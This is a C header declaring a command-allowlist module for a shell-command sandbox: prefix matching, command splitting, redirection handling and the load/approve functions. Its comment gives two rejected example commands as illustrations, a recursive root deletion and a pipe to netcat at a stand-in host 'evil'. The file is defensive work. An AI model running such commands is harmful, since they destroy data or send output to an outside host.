#ifndef ALLOWLIST_H
#define ALLOWLIST_H

#include <stdbool.h>
#include <stddef.h>

/*
 * Command allowlist (Phase 8).
 *
 * An allowlist is a set of approved command PREFIXES such as "git status",
 * "ls", "make" or "./test". A command is approved only if EVERY segment of it
 * starts with an approved prefix, where a prefix matches on whole words:
 * "make" approves "make -j4" but not "makefoo"; "git status" approves
 * "git status -s" but not "git stash".
 *
 * The command is split on ; | || & && newline backtick $( ( and ) first, so
 * "git status; rm -rf /" and "ls | nc evil 4444" are rejected because the
 * second segment is not approved. Redirections are not approved either (a
 * segment containing < or > is refused) except the harmless "2>&1",
 * ">/dev/null" and "2>/dev/null" forms, which are removed before splitting.
 *
 * The check runs on the CANONICALIZED command (quotes, $IFS tricks and
 * wrappers already resolved) and is fail-closed: anything it cannot classify
 * is not approved. Quoted separators are not special after canonicalization,
 * so `echo "a;b"` is refused (conservative by design). An empty command (no
 * segments) is not approved.
 *
 * File format: one prefix per line, '#' comments, blank lines ignored,
 * surrounding blanks trimmed. SQL tools are matched on the lower-cased query,
 * so SQL prefixes (e.g. "select") must be lower-case.
 */

#define ALLOWLIST_ENTRY_MAX 128

typedef enum {
    CAGE_MODE_BLOCKLIST = 0,   /* signatures + entropy only (default)                       */
    CAGE_MODE_ALLOWLIST,       /* approved prefixes only                                    */
    CAGE_MODE_HYBRID           /* approved prefixes AND signatures + entropy                */
} CageMode;

/* "blocklist" | "allowlist" | "hybrid" */
bool        cage_mode_parse(const char *s, CageMode *out);
const char *cage_mode_name(CageMode m);

typedef struct Allowlist Allowlist;

Allowlist *allowlist_create(void);
void       allowlist_destroy(Allowlist *a);

/* Adds one prefix (trimmed). False on OOM or an empty/over-long prefix. */
bool   allowlist_add(Allowlist *a, const char *prefix);
size_t allowlist_count(const Allowlist *a);

/* Loads a file; malformed (over-long) lines are reported on stderr and skipped.
 * False if the file cannot be opened or on OOM. */
bool   allowlist_load_file(Allowlist *a, const char *path, size_t *added);

/*
 * True if every segment of `cmd` is approved. When false and `bad` is not NULL,
 * the first unapproved segment (trimmed, truncated to bad_cap-1) is copied to
 * it. `len` must be < MAX_PAYLOAD_LEN.
 */
bool allowlist_approves(const Allowlist *a, const char *cmd, size_t len, char *bad, size_t bad_cap);

#endif
